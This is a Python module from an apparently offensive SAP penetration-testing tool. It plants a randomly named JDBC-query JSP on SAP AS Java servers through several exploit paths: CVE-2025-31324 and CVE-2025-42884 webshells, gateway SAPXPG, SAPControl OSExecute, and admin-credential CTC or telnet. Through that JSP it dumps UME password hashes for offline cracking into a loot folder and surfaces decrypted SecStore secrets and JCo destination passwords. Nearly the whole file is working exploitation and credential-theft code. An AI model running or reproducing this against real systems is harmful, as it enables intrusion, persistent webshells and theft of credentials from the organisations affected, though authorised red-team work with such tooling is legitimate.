#!/usr/bin/env python3
"""Java DB / data extraction — JSP-based primitives for AS Java targets.

Extracted from modules/exploitation/sapmap_exploit.py.  All public
names are re-exported from sapmap_exploit so existing callers continue
to work unchanged.

Module-level imports of `_deploy_jsp_via_ctc`, `_deploy_jsp_via_telnet`,
and `execute_cve_2025_31324_via_shell` work because each is defined in
sapmap_exploit BEFORE the re-export point of this module (line ~1319).

Three forward-referenced helpers are lazy-imported inside the
functions that need them — Python resolves them on first call, by
which time sapmap_exploit is fully loaded:

  * `_deploy_jsp_via_gw`        (defined at line ~3971)
  * `_java_jsp_target_path`     (defined at line ~3959)
  * `extract_java_secstore`     (defined at line ~2480)
"""
from __future__ import annotations

import logging
import os
import re

from sapmap_models import (
    SAPNode, SAPMAPState, Credentials, Finding, Severity, RFCConnection,
    InstanceInfo,
)
from sapmap_errors import format_rfc_exception
from sapmap_exploit import (
    _deploy_jsp_via_ctc,
    _deploy_jsp_via_telnet,
    _ctc_deploy_available,
    _telnet_deploy_available,
    execute_cve_2025_31324_via_shell,
)

logger = logging.getLogger(__name__)


# ---------------------------------------------------------------------------
# Jasper-compile race helper — exported so sap_java_secstore_runner can
# share the same retry policy.  Tomcat compiles JSPs lazily on first
# request and the page-cache view of a freshly-written file can lag the
# disk write by a second or two on a busy node.  Polling with backoff
# turns the would-be HTTP 404 into a 200 once compilation finishes.
# ---------------------------------------------------------------------------

def _wait_for_jsp_ready(jsp_url: str, sid: str = "?",
                          label: str = "JSP",
                          delays=(0, 1, 2, 3, 5, 8)) -> bool:
    """Poll the given URL until it answers HTTP 200, or until the
    full retry budget is exhausted.  Returns True on success, False on
    sustained failure.  Each attempt is logged with the cumulative
    elapsed time so the operator sees the wait happening.

    Default budget: 0+1+2+3+5+8 = 19 s across 6 attempts.  Same as
    deploy_create_user_jsp_via_cve_31324's post-write probe.

    A GET (no params) is sufficient — most SAPMAP JSPs respond 200
    with a small status banner when called without args, which is
    exactly the readiness signal we want.
    """
    import time as _time
    import urllib.request as _urlreq
    import urllib.error as _urlerr
    import ssl as _ssl

    elapsed = 0
    last_status = 0
    last_err = ""
    for attempt, delay in enumerate(delays, 1):
        if delay:
            _time.sleep(delay)
            elapsed += delay
        try:
            ctx = _ssl._create_unverified_context()
            req = _urlreq.Request(jsp_url, headers={"User-Agent": "SAPMAP/1.0"})
            with _urlreq.urlopen(req, timeout=10, context=ctx) as r:
                last_status = r.status
        except _urlerr.HTTPError as e:
            last_status = e.code
            last_err = ""
        except (_urlerr.URLError, TimeoutError, OSError) as e:
            last_status = 0
            last_err = str(e)
        if last_status == 200:
            if attempt > 1:
                print(f"[*] {sid}: {label} ready after attempt "
                      f"{attempt} ({elapsed}s of compile-window wait)")
            return True
        print(f"[*] {sid}: {label} probe attempt {attempt}/{len(delays)} → "
              f"HTTP {last_status or 'error'}"
              + (f" ({last_err})" if last_err else "")
              + ("; compilation may still be pending"
                 if last_status == 404 else "; will retry"))
    return False


def _ensure_java_db_jsp(node: SAPNode) -> str:
    """Return the URL of a deployed JDBC-query JSP on `node`, deploying one
    via CVE-2025-31324 or GW SAPXPG if not already present.

    The JSP runs SELECTs through the SecStoreFS-decrypted jdbc/pool/<SID>
    credentials.  Returns "" on failure.
    """
    # Lazy-imported (defined later in sapmap_exploit than this module's
    # re-export point).  Resolved on first call.
    from sapmap_exploit import _deploy_jsp_via_gw, _java_jsp_target_path

    import sap_java_db as _jdb
    from sap_cve_2025_31324 import write_file_via_shell
    import random as _r, string as _s
    from datetime import datetime as _dt

    # Re-use any cached java DB JSP if it still answers.
    if not hasattr(node, "java_db_jsps") or node.java_db_jsps is None:
        node.java_db_jsps = []
    for cached in list(node.java_db_jsps):
        url = cached.get("url") if isinstance(cached, dict) else None
        if not url:
            continue
        # Quick aliveness check via a trivial SELECT.
        print(f"[*] {node.sid}: probing cached JDBC JSP {url}")
        try:
            r = _jdb.invoke_jdbc_query(url, node.sid,
                                        "SELECT 1 FROM DUAL",
                                        max_rows=1, timeout=8)
        except Exception:
            r = {"success": False}
        if r.get("success") or r.get("error", "").startswith("HTTP"):
            print(f"[+] {node.sid}: reusing cached JDBC JSP — no redeploy needed")
            return url
        # Stale — drop from cache.
        print(f"[!] {node.sid}: cached JDBC JSP no longer responds — discarding")
        node.java_db_jsps.remove(cached)

    # Issue #255 — resolve host AND port from the owning instance
    # (previously host was node.ip, paired with an instance-derived
    # port — wrong box on a multi-host node).  host_for_jsp is also
    # what the JSP URL below is built against, so the deploy writes
    # to the box the URL will later fetch from.
    #
    # Adversarial review of the first #255 cut caught: delegating the
    # whole resolution to _find_java_http_endpoint made its convention
    # step (5NN00 unconditionally) fire ahead of the authoritative
    # /useradmin/ sweep below — so a node with scanned instances but
    # no Java HTTP actually listening would get http_port=50000 by
    # convention and the sweep's "does this port answer?" probe
    # never ran.  Restore the pre-#255 ordering inline: CVE scalar,
    # labelled java_http, THEN the sweep, THEN the helper (which is
    # now label+convention only).
    from sapmap_exploit import (_find_java_http_endpoint, _inst_host,
                                 _host_for_port)
    http_port = int(getattr(node, "cve_2025_31324_port", 0) or 0)
    host_for_jsp = _host_for_port(node, http_port) if http_port else ""
    if not http_port:
        for inst in node.instances:
            for p, svc in (inst.ports or {}).items():
                if svc == "java_http":
                    http_port = p
                    host_for_jsp = _inst_host(inst, node)
                    break
            if http_port:
                break
    if not http_port:
        # Self-discovery: probe /useradmin/ across the common Java
        # HTTP ports (50N00) — but at each INSTANCE's own host, not
        # a single node-level fallback (issue #255).  Covers the case
        # where the port came from a lateral-pivot destination (e.g.
        # S4H_TO_SJJ at :50200) and no fingerprint pass ran against
        # the node.
        try:
            import sapmap_rfc as _rfc_pre
            _seen = set()
            _cands = []  # (host, port) pairs
            for _inst in getattr(node, "instances", []) or []:
                _inst_h = _inst_host(_inst, node)
                if not _inst_h:
                    continue
                try:
                    _nn = int(_inst.instance_nr)
                    _p = 50000 + _nn * 100
                    key = (_inst_h, _p)
                    if key not in _seen:
                        _seen.add(key); _cands.append(key)
                except (ValueError, AttributeError, TypeError):
                    pass
            # Fallback blind sweep uses node-level host (no owning
            # instance to attribute these to).
            _node_h = node.ip or node.hostname
            if _node_h:
                for _fb in (50000, 50100, 50200, 50300):
                    key = (_node_h, _fb)
                    if key not in _seen:
                        _seen.add(key); _cands.append(key)
            if _cands:
                print(f"[*] {node.sid}: no Java HTTP port on node — sweeping "
                      f"{len(_cands)} candidate(s) via /useradmin/ probe")
            for _h, _p in _cands:
                _url = f"http://{_h}:{_p}/useradmin/"
                _r = _rfc_pre.http_basic_auth_probe(
                    _url, "sapmap_probe", "x", timeout=3.0)
                if _r.get("ok"):
                    print(f"[+] {node.sid}: probe found live Java "
                          f"HTTP port {_p} on {_h} "
                          f"(HTTP {_r.get('status')})")
                    http_port = _p
                    host_for_jsp = _h
                    # Issue #255 — backfill onto the OWNING instance
                    # (the one whose _inst_host matched _h), not the
                    # first-instance-wins pre-#255 behaviour that
                    # poisoned _host_for_port on multi-host nodes.
                    from sapmap_exploit import _mark_java_http_port
                    _mark_java_http_port(node, _p, host=_h)
                    break
        except Exception as _e:
            print(f"[!] {node.sid}: Java HTTP port sweep errored "
                  f"({type(_e).__name__}: {_e}) — will bail out")
    if not http_port:
        print(f"[-] {node.sid}: no Java HTTP port known — cannot deploy JDBC JSP")
        return ""
    if not host_for_jsp:
        host_for_jsp = node.ip or node.hostname
    java_inst = (http_port - 50000) // 100

    jsp_name = "jdb" + "".join(_r.choice(_s.ascii_lowercase) for _ in range(6)) + ".jsp"
    target_path = _java_jsp_target_path(node, java_inst, jsp_name)
    jsp_url = f"http://{host_for_jsp}:{http_port}/irj/{jsp_name}"
    _ctc_ok    = _ctc_deploy_available(node)
    _telnet_ok = (not _ctc_ok) and _telnet_deploy_available(node)
    # SAPControl OSExecute pivot — when a Type-G destination has been
    # verified as an OS shell against this node's sapstartsrv, we can
    # write the JSP directly to disk via the same chunked-echo pattern
    # the GW SAPXPG path uses.  _deploy_jsp_via_gw internally calls
    # execute_os_command, which picks the SAPControl channel over GW
    # when both are present — so the same helper covers both cases.
    _sc_osexec_ok = bool(getattr(node, "_cached_sapcontrol_pivot", None))
    # CVE-2025-42884 (EP PCM JNDI→RMI) — a Java-native unauth RCE that drops
    # a write-capable JSP webshell.  Windows-only for now (matches
    # drop_cve_2025_42884_shell's own OS gate), so skip it on a known-Linux
    # node and let the admin-cred CTC/telnet paths try.  Preferred over
    # CTC/telnet otherwise: it needs no UME admin and no specific admin
    # endpoint, exactly the gap that strands a hardened Java-only box whose
    # /ctc/ConfigServlet has been removed.
    from sapmap_exploit import (execute_cve_2025_42884_via_shell,
                                _cve_42884_available)
    _os_lc = (node.os_type or "").lower()
    _os_windowsish = (not _os_lc) or ("windows" in _os_lc) or ("nt" in _os_lc)
    _cve_42884_ok = (_cve_42884_available()
                     and bool(getattr(node, "cve_2025_42884_vulnerable", False))
                     and _os_windowsish)
    delivery = ("CVE-2025-31324" if node.cve_2025_31324_vulnerable
                else "GW SAPXPG"  if node.gw_vulnerable
                else "SAPControl OSExecute" if _sc_osexec_ok
                else "CVE-2025-42884 (JNDI→RMI webshell)" if _cve_42884_ok
                else "CTC ConfigServlet (UME admin)" if _ctc_ok
                else "Telnet (UME admin)" if _telnet_ok
                else "NONE")
    print(f"[*] {node.sid}: Deploying JDBC-query JSP via {delivery}")
    print(f"[*] {node.sid}:   JSP name      : {jsp_name}")
    print(f"[*] {node.sid}:   JSP source    : {len(_jdb.JDBC_QUERY_JSP)} bytes")
    print(f"[*] {node.sid}:   target path   : {target_path}")
    print(f"[*] {node.sid}:   reachable URL : {jsp_url}")

    # Deploy via CVE-31324 if available (preferred), else GW.
    if node.cve_2025_31324_vulnerable:
        execute_cve_2025_31324_via_shell(node, "cmd.exe /C echo sapmap_prime")
        if not node.cve_2025_31324_shells:
            print(f"[-] {node.sid}: no JSP webshell available")
            return ""
        shell_url = node.cve_2025_31324_shells[-1]["url"]
        print(f"[*] {node.sid}:   write via     : CVE-31324 webshell @ "
              f"{shell_url}")
        w = write_file_via_shell(shell_url, target_path,
                                   _jdb.JDBC_QUERY_JSP.encode("utf-8"))
        if not w.get("success"):
            print(f"[-] {node.sid}: JDBC JSP write failed: {w.get('error')}")
            return ""
        print(f"[+] {node.sid}:   wrote {w['chunks_written']} chunk(s) of "
              f"base64 + certutil-decoded into {target_path}")
    elif node.gw_vulnerable or _sc_osexec_ok:
        # _deploy_jsp_via_gw calls execute_os_command internally, which
        # transparently picks the right channel: GW SAPXPG when the
        # gateway is vulnerable, else the SAPControl OSExecute pivot
        # when a verified Type-G destination has been cached.  Either
        # way we get chunked base64-echo + decode into target_path.
        w = _deploy_jsp_via_gw(node, _jdb.JDBC_QUERY_JSP.encode("utf-8"),
                                 target_path, label="JDBC-query JSP")
        if not w.get("success"):
            print(f"[-] {node.sid}: JDBC JSP OS-exec write failed: "
                  f"{w.get('error', '?')}")
            return ""
        print(f"[+] {node.sid}:   wrote {w.get('bytes_written', 0)} bytes "
              f"via {w.get('method', 'os_exec')}")
    elif _cve_42884_ok or _ctc_ok or _telnet_ok:
        # Java-native + post-RECON deploy paths, tried in reliability order
        # with fall-through on failure (the multi-method-chain convention):
        #   1. CVE-2025-42884 webshell — unauth, no admin endpoint needed.
        #      Reuses the live JSP webshell from user-create when present,
        #      else drops a fresh one; execute_cve_2025_42884_via_shell
        #      re-drops via 42884 when the cached shell is stale and
        #      drop_cve_2025_42884_shell backfills node.cve_2025_31324_port,
        #      so write_file_via_shell works unchanged.
        #   2. CTC ConfigServlet (UME admin) — HTTP, same port as RECON.
        #   3. Telnet (UME admin) — for hardened targets that removed
        #      /ctc/ConfigServlet.
        r = None
        attempted = []
        if _cve_42884_ok:
            attempted.append("CVE-42884")
            from sap_cve_2025_31324 import write_file_via_shell
            execute_cve_2025_42884_via_shell(
                node, "cmd.exe /C echo sapmap_prime")
            if getattr(node, "cve_2025_31324_shells", None):
                shell_url = node.cve_2025_31324_shells[-1]["url"]
                print(f"[*] {node.sid}:   write via     : CVE-42884 "
                      f"webshell @ {shell_url}")
                r = write_file_via_shell(
                    shell_url, target_path,
                    _jdb.JDBC_QUERY_JSP.encode("utf-8"))
                if r.get("success"):
                    print(f"[+] {node.sid}:   wrote "
                          f"{r.get('chunks_written', 0)} chunk(s) of "
                          f"base64 via CVE-42884 webshell")
                else:
                    print(f"[!] {node.sid}: CVE-42884 JDBC JSP write "
                          f"failed: {r.get('error')}")
                    r = None
            else:
                print(f"[!] {node.sid}: CVE-2025-42884 webshell "
                      f"unavailable — trying post-RECON paths")
        if (not r or not r.get("success")) and _ctc_ok:
            attempted.append("CTC")
            r = _deploy_jsp_via_ctc(node,
                                     _jdb.JDBC_QUERY_JSP.encode("utf-8"),
                                     target_path, label="JDBC-query JSP")
            if r.get("success"):
                print(f"[+] {node.sid}:   wrote {r.get('bytes_written', 0)} "
                      f"bytes via {r.get('method', '?')}")
            else:
                print(f"[!] {node.sid}: CTC deploy failed: "
                      f"{r.get('error', '?')}")
                r = None
        if (not r or not r.get("success")) and _telnet_deploy_available(node):
            attempted.append("Telnet")
            print(f"[*] {node.sid}: falling back to Telnet (UME admin) …")
            r = _deploy_jsp_via_telnet(node,
                                         _jdb.JDBC_QUERY_JSP.encode("utf-8"),
                                         target_path, label="JDBC-query JSP")
            if r.get("success"):
                print(f"[+] {node.sid}:   wrote {r.get('bytes_written', 0)} "
                      f"bytes via telnet method={r.get('method', '?')}")
        if not r or not r.get("success"):
            err = (r or {}).get("error", "deploy failed")
            print(f"[-] {node.sid}: all post-RECON deploy paths failed "
                  f"({'/'.join(attempted) or 'none'}): {err}")
            node.java_deploy_blocked = True
            return ""
        node.java_deploy_blocked = False
    else:
        print(f"[-] {node.sid}: no deployment path "
              f"(CVE-31324 vuln={node.cve_2025_31324_vulnerable}, "
              f"GW vuln={node.gw_vulnerable}, "
              f"SAPControl OSExecute={_sc_osexec_ok}, "
              f"CVE-42884 vuln={getattr(node, 'cve_2025_42884_vulnerable', False)}, "
              f"Java-admin-user=no)")
        return ""

    print(f"[+] {node.sid}: JDBC-query JSP at {jsp_url}")
    # Warm-up probe: Tomcat/Jasper compiles JSPs lazily on first
    # request, and the page-cache view of a freshly-written file can
    # lag the disk write by a second or two on a busy J2EE node.
    # Without this loop, the very first invoke_jdbc_query() call from
    # extract_java_password_hashes / assess_java_impact /
    # read_java_destinations frequently saw HTTP 404 even though the
    # webshell sibling had just served the chunked write.  Same retry
    # budget as deploy_create_user_jsp_via_cve_31324 (~19 s).
    if not _wait_for_jsp_ready(jsp_url, sid=node.sid, label="JDBC JSP"):
        print(f"[-] {node.sid}: JDBC JSP {jsp_url} never became reachable "
              f"after compile-window retries — caller may still try to "
              f"use it but expect HTTP 404")
    node.java_db_jsps.append({
        "url": jsp_url,
        "deployed_at": _dt.now().isoformat(),
    })
    return jsp_url


def download_java_table(node: SAPNode, table: str, fields: str = "",
                          where: str = "", max_rows: int = 500) -> dict:
    """Run a SELECT against the Java stack's DB and return rows.

    Returns dict {success, columns, rows, row_count, jsp_url, error}.
    """
    import sap_java_db as _jdb
    if "JAVA" not in (node.system_type or "").upper():
        return {"success": False, "error": "Not a Java/dual-stack system"}
    jsp_url = _ensure_java_db_jsp(node)
    if not jsp_url:
        return {"success": False,
                "error": "Could not deploy JDBC JSP (need CVE-2025-31324, "
                         "CVE-2025-42884, GW SAPXPG, SAPControl OSExecute pivot, "
                         "or UME admin cred)"}
    cols = fields.strip() if fields else "*"
    sql = f"SELECT {cols} FROM {table}"
    if where.strip():
        sql += f" WHERE {where}"
    print(f"[*] {node.sid}: SQL → {sql}  (max {max_rows} rows)")
    r = _jdb.invoke_jdbc_query(jsp_url, node.sid, sql, max_rows=max_rows)
    r["jsp_url"] = jsp_url
    if r.get("success"):
        print(f"[+] {node.sid}: returned {r['row_count']} row(s), "
              f"{len(r.get('columns', []))} column(s)")
    else:
        print(f"[-] {node.sid}: query failed: {r.get('error', '?')}")
    return r


def extract_java_password_hashes(node: SAPNode) -> dict:
    """Dump UME_STRINGS j_user/j_password pairs for offline cracking.

    Saves a `hashes_<SID>_<timestamp>.txt` to loot/ in the standard
    `username:{ALG, ITER, SLEN}base64(hash||salt)` format with a header
    documenting the algorithm.

    Returns dict {success, count, hashes, file_path, error}.
    """
    # Lazy: extract_java_secstore is defined later in sapmap_exploit.
    from sapmap_exploit import extract_java_secstore

    import sap_java_db as _jdb
    import os as _os
    from datetime import datetime as _dt
    if "JAVA" not in (node.system_type or "").upper():
        return {"success": False, "error": "Not a Java/dual-stack system"}
    print(f"[*] {node.sid}: ===== Java password material extraction =====")
    print(f"[*] {node.sid}: Step 1/3 — ensure JDBC-query JSP is deployed")
    jsp_url = _ensure_java_db_jsp(node)
    if not jsp_url:
        return {"success": False,
                "error": "Could not deploy JDBC JSP "
                         "(need CVE-2025-31324, CVE-2025-42884, GW SAPXPG, "
                         "SAPControl OSExecute pivot, or UME admin cred)"}

    print(f"[*] {node.sid}: Step 2/3 — query UME_STRINGS for j_password rows")
    print(f"[*] {node.sid}:   SQL: {_jdb.UME_HASH_QUERY}")
    print(f"[*] {node.sid}:   POST → {jsp_url}")
    qr = _jdb.invoke_jdbc_query(jsp_url, node.sid,
                                  _jdb.UME_HASH_QUERY, max_rows=10000)
    hashes = []
    ume_err = ""
    if qr.get("success"):
        print(f"[+] {node.sid}:   raw rows returned: {qr.get('row_count', 0)} "
              f"(columns: {qr.get('columns', [])})")
        hashes = _jdb.parse_password_hashes(qr)
        print(f"[+] {node.sid}:   parsed into {len(hashes)} UME hash(es)")
        for h in hashes:
            algo = h.get("algorithm", "?")
            iters = h.get("iterations", 0)
            print(f"[+] {node.sid}:     {h['username']:30s} "
                  f"[{algo}, {iters} iterations]")
    else:
        ume_err = qr.get("error", "query failed")
        print(f"[-] {node.sid}:   UME hash query failed: {ume_err}")

    # Diagnostic — if the primary j_password query came back empty, list
    # every ATTR that looks password-related so the operator can see
    # what this kernel actually stores.  NW 7.0 SolMan, older UME
    # builds, and custom datasources sometimes key passwords under
    # different names (e.g. jSaltedHashedPassword, Password, HASHED_PWD,
    # PWDSALTEDHASH).
    if qr.get("success") and not hashes:
        diag_sql = (
            "SELECT ATTR, COUNT(*) AS C FROM UME_STRINGS "
            "WHERE LOWER(ATTR) LIKE '%pass%' "
            "   OR LOWER(ATTR) LIKE '%pwd%' "
            "   OR LOWER(ATTR) LIKE '%hash%' "
            "   OR LOWER(ATTR) LIKE '%secret%' "
            "   OR LOWER(ATTR) LIKE '%credential%' "
            "GROUP BY ATTR ORDER BY ATTR"
        )
        print(f"[*] {node.sid}:   0 hashes parsed — running ATTR diagnostic")
        print(f"[*] {node.sid}:   SQL: {diag_sql}")
        dq = _jdb.invoke_jdbc_query(jsp_url, node.sid, diag_sql, max_rows=200)
        if dq.get("success") and dq.get("rows"):
            print(f"[+] {node.sid}:   UME_STRINGS password-related ATTR values:")
            for r in dq["rows"]:
                attr = (r[0] if len(r) > 0 else "").strip()
                cnt  = (r[1] if len(r) > 1 else "").strip()
                print(f"[+] {node.sid}:     {attr:50s} × {cnt}")
            print(f"[*] {node.sid}:   If 'j_password' is absent, the kernel "
                  f"stores hashes under a different attribute — raise an "
                  f"issue with the ATTR list above.")
        elif dq.get("success"):
            print(f"[!] {node.sid}:   no password-related ATTR names at all "
                  f"in UME_STRINGS — hashes may live in UME_BLOBS (BLOB "
                  f"column) or in the ABAP backend (PWDSALTEDHASH/USR02)")
        else:
            print(f"[-] {node.sid}:   ATTR diagnostic query failed: "
                  f"{dq.get('error', '?')}")

        # UME-federation hint: if ume.r3.connection.* keys are in SecStore,
        # the UME is backed by an ABAP system's USR02 — only users marked
        # "UME Database" in NWA land in UME_STRINGS, while ABAP users
        # authenticate against the backend and have their hashes there.
        try:
            ume_r3_keys = [r for r in (node.java_secstore_entries or [])
                             if (r.get("name") or "").startswith("#~ume.r3.")]
        except Exception:
            ume_r3_keys = []
        if ume_r3_keys:
            backend_sid = ""
            for r in ume_r3_keys:
                nm = (r.get("name") or "")
                m = re.search(r"#~ume\.r3\.connection\.([A-Za-z0-9]+)\.",
                               nm)
                if m and m.group(1).lower() != "master":
                    backend_sid = m.group(1).upper()
                    break
            print(f"[*] {node.sid}:   federation note — SecStore has "
                  f"{len(ume_r3_keys)} ume.r3.connection.* key(s); UME is "
                  f"backed by an ABAP system"
                  + (f" (likely {backend_sid})" if backend_sid else "")
                  + ".  Only 'UME Database' users (the 16 service "
                  f"accounts in NWA: anonymous, cup_app, deploy_service, "
                  f"etc.) live in UME_STRINGS.  ABAP users' hashes are "
                  f"in the backend's USR02 — download them via the "
                  f"backend node's 'ABAP password hashes' action.")

    # Pull cleartext credential entries from J2EE_CONFIGENTRY (per user
    # request).  These are already SecStoreFS-decrypted by the
    # "Download Java Secure Store" action which caches them on the node.
    # If that hasn't been run, trigger it now so the rows are available.
    print(f"[*] {node.sid}: Step 3/3 — surface J2EE_CONFIGENTRY "
          f"password-like entries")
    if not (node.java_secstore_entries or []):
        print(f"[*] {node.sid}:   SecStore not yet decrypted — running "
              f"extract_java_secstore() now to populate the cache")
        from sapmap_state import SAPMAPState as _MS
        extract_java_secstore(node, _MS())   # transient state; just want the
                                              # node-level cache populated
    else:
        print(f"[*] {node.sid}:   SecStore already decrypted — using cached "
              f"{len(node.java_secstore_entries)} entries")
    configentry_secrets = []
    for row in node.java_secstore_entries or []:
        if row.get("source") != "J2EE_CONFIGENTRY":
            continue
        name_l = (row.get("name") or "").lower()
        if any(k in name_l for k in ("pass", "pwd", "secret",
                                       "credential", "key")):
            configentry_secrets.append({
                "cid":       row.get("cid", ""),
                "name":      row.get("name", ""),
                "value":     row.get("value", ""),
                # Carry through any destination context that was
                # resolved when the SecStore was decrypted — lets us
                # label anonymous #~logon.password / #~jco.client.passwd
                # entries with their destination name, user, and host.
                "dest_name": row.get("dest_name", ""),
                "dest_user": row.get("dest_user", ""),
                "dest_host": row.get("dest_host", ""),
            })
    print(f"[+] {node.sid}:   surfaced {len(configentry_secrets)} "
          f"password-like configentry rows")
    for s in configentry_secrets:
        # Mask values longer than a few chars
        v = s.get("value", "")
        if v and len(v) > 4:
            preview = "•" * min(len(v), 8) + f" ({len(v)}B)"
        elif v:
            preview = repr(v)
        else:
            preview = "(empty)"
        # Build context suffix: "  [dest=X user=Y host=Z]"
        ctx_parts = []
        if s.get("dest_name"):
            ctx_parts.append(f"dest={s['dest_name']}")
        if s.get("dest_user"):
            ctx_parts.append(f"user={s['dest_user']}")
        if s.get("dest_host"):
            ctx_parts.append(f"host={s['dest_host']}")
        ctx_suffix = f"  [{' '.join(ctx_parts)}]" if ctx_parts else ""
        print(f"[+] {node.sid}:     {s['name']:45s} = {preview}{ctx_suffix}")

    if not hashes and not configentry_secrets:
        return {"success": False, "error": ume_err or "no hashes or secrets found"}

    # Persist to disk.
    import sapmap_state as _ss
    loot_dir = _ss.ensure_loot_dir("hashes")
    ts = _dt.now().strftime("%Y%m%d_%H%M%S")
    fname = f"hashes_java_{node.sid}_{ts}.txt"
    fpath = _os.path.join(loot_dir, fname)
    text = _jdb.hashes_to_text(hashes, configentry_secrets)
    with open(fpath, "w", encoding="utf-8") as f:
        f.write(text)
    print(f"[+] {node.sid}: ===== summary =====")
    print(f"[+] {node.sid}:   {len(hashes)} UME hash(es) (Section 1 of file)")
    print(f"[+] {node.sid}:   {len(configentry_secrets)} configentry "
          f"secret(s) (Section 2 of file)")
    print(f"[+] {node.sid}:   file: {fpath} ({len(text)} bytes)")
    return {"success": True,
            "count": len(hashes),
            "configentry_secret_count": len(configentry_secrets),
            "hashes": hashes,
            "configentry_secrets": configentry_secrets,
            "file_path": fpath}


def assess_java_impact(node: SAPNode, state: SAPMAPState) -> dict:
    """Run business-impact scenarios against an AS Java target.

    Inventories the deployed components by querying every distinct
    deployment-name token from J2EE_CONFIGENTRY (rows whose NAME looks
    like `sap.com/<package>*<timestamp>*<revision>`), grabs any
    audit-related ConfigTool property names, and feeds both into
    sap_java_impact.assess() which runs PI/PO, NWDI/CTS+, HR/ESS,
    KMC/Search, and audit-tamper scenarios.

    Results land on node.impact_results (same field the ABAP impact
    module already uses).
    """
    import sap_java_db as _jdb
    import sap_java_impact as _imp

    result = {"success": False, "results": [], "components": 0,
              "error": ""}
    if "JAVA" not in (node.system_type or "").upper():
        result["error"] = "Not a Java/dual-stack system"
        return result

    print(f"[*] {node.sid}: ===== Java business-impact assessment =====")
    print(f"[*] {node.sid}: Step 1/3 — ensure JDBC-query JSP is deployed")
    jsp_url = _ensure_java_db_jsp(node)
    if not jsp_url:
        result["error"] = "Could not deploy JDBC JSP (need CVE-2025-31324, CVE-2025-42884, GW SAPXPG, SAPControl OSExecute pivot, or UME admin cred)"
        return result

    print(f"[*] {node.sid}: Step 2/3 — inventory deployed components from "
          f"J2EE_CONFIGENTRY")
    qr = _jdb.invoke_jdbc_query(
        jsp_url, node.sid,
        # Distinct deployment-name tokens.  These are the `sap.com/<pkg>`
        # NAME entries scattered across many CIDs (see e.g. the "JDBC dump"
        # we already saw — every webapp shows up here).  Strip the
        # *<timestamp>*<rev> suffix client-side for cleaner pattern matching.
        "SELECT DISTINCT NAME FROM J2EE_CONFIGENTRY "
        "WHERE NAME LIKE 'sap.com/%' OR NAME LIKE 'caf~%' "
        "OR NAME LIKE 'tc~%'",
        max_rows=5000)
    if not qr.get("success"):
        result["error"] = qr.get("error", "component query failed")
        print(f"[-] {node.sid}: component query failed: {result['error']}")
        return result

    components = []
    for row in qr.get("rows", []):
        if not row:
            continue
        name = row[0] or ""
        # Strip "*<timestamp>*<revision>" trailers SAP appends to deployments
        norm = re.sub(r"\*\d+\*\d+$", "", name)
        components.append(norm)
    components = sorted(set(components))
    result["components"] = len(components)
    print(f"[+] {node.sid}:   {len(components)} distinct deployment(s) "
          f"inventoried")

    # Audit-related property names — used by the audit-tamper scenario.
    qr2 = _jdb.invoke_jdbc_query(
        jsp_url, node.sid,
        "SELECT DISTINCT NAME FROM J2EE_CONFIGENTRY "
        "WHERE LOWER(NAME) LIKE '%audit%'",
        max_rows=500)
    audit_props = []
    if qr2.get("success"):
        for row in qr2.get("rows", []):
            if row and row[0]:
                audit_props.append(row[0])
    print(f"[+] {node.sid}:   {len(audit_props)} audit-related "
          f"property name(s) found")

    # UME user count — used by the SSO/availability scenario to quantify
    # blast radius (number of accounts that would be locked out by a
    # destructive UPDATE on UME_STRINGS).
    qr3 = _jdb.invoke_jdbc_query(
        jsp_url, node.sid,
        "SELECT COUNT(*) FROM UME_STRINGS WHERE ATTR = 'uniquename'",
        max_rows=1)
    ume_user_count = 0
    if qr3.get("success") and qr3.get("rows"):
        try:
            ume_user_count = int(qr3["rows"][0][0])
        except (ValueError, TypeError, IndexError):
            ume_user_count = 0
    print(f"[+] {node.sid}:   {ume_user_count} UME user account(s)")

    print(f"[*] {node.sid}: Step 3/3 — running impact scenarios")
    impact_results = _imp.assess(components, audit_properties=audit_props,
                                   ume_user_count=ume_user_count)
    print(f"[+] {node.sid}: ===== {len(impact_results)} scenario(s) "
          f"matched this stack =====")
    for r in impact_results:
        print(f"[+] {node.sid}:   [{r.severity_label}] {r.scenario}")
        print(f"[+] {node.sid}:     headline: {r.headline}")
        if r.sample_records:
            sample = r.sample_records[:3]
            print(f"[+] {node.sid}:     evidence (first {len(sample)}): "
                  f"{', '.join(sample)}")

    # Persist on the node — same field the ABAP impact module writes to,
    # rendered by the existing impact_view modal.
    node.impact_results = [r.to_dict() for r in impact_results]
    result["results"] = node.impact_results
    result["success"] = True
    return result


def read_java_destinations(node: SAPNode, state: SAPMAPState) -> dict:
    """Enumerate JCo destinations in J2EE_CONFIGENTRY, decrypt their
    passwords, and plot each one onto the SAPMAP:

      - Existing target node (matched by SID)         -> add credentials
                                                          + draw an RFC edge
      - No target on the map yet                      -> silent-add an
                                                          ABAP node with
                                                          the destination
                                                          host info, then
                                                          credentials + edge

    Returns dict {success, destinations: [...], added_nodes, added_edges,
                   credentials_added, error}.
    """
    # Lazy: extract_java_secstore is defined later in sapmap_exploit.
    from sapmap_exploit import extract_java_secstore

    import sap_java_db as _jdb
    from datetime import datetime as _dt

    result = {"success": False, "destinations": [], "added_nodes": 0,
              "added_edges": 0, "credentials_added": 0, "error": ""}

    if "JAVA" not in (node.system_type or "").upper():
        result["error"] = "Not a Java/dual-stack system"
        return result

    print(f"[*] {node.sid}: ===== Read JCo destinations =====")
    print(f"[*] {node.sid}: Step 1/3 — ensure JDBC-query JSP is deployed")
    jsp_url = _ensure_java_db_jsp(node)
    if not jsp_url:
        result["error"] = "Could not deploy JDBC JSP (need CVE-2025-31324, CVE-2025-42884, GW SAPXPG, SAPControl OSExecute pivot, or UME admin cred)"
        return result

    print(f"[*] {node.sid}: Step 2/3 — query J2EE_CONFIGENTRY for "
          f"`#~%` rows under any CID with #~destination.name")
    print(f"[*] {node.sid}:   SQL: {_jdb.JCO_DESTINATIONS_QUERY[:80]}...")
    qr = _jdb.invoke_jdbc_query(jsp_url, node.sid,
                                  _jdb.JCO_DESTINATIONS_QUERY,
                                  max_rows=10000)
    if not qr.get("success"):
        result["error"] = qr.get("error", "query failed")
        print(f"[-] {node.sid}: query failed: {result['error']}")
        return result
    dests = _jdb.group_destinations(qr)
    print(f"[+] {node.sid}:   parsed {len(dests)} JCo destination(s) from "
          f"{qr.get('row_count', 0)} property rows")
    for d in dests:
        print(f"[+] {node.sid}:     {d['name']:30s} -> "
              f"{d.get('target_sid','?'):4s}@{d.get('ashost','?')}:"
              f"{d.get('sysnr','?')} client={d.get('client','?')} "
              f"user={d.get('user','?') or '<empty>'}")

    if not dests:
        result["success"] = True
        return result

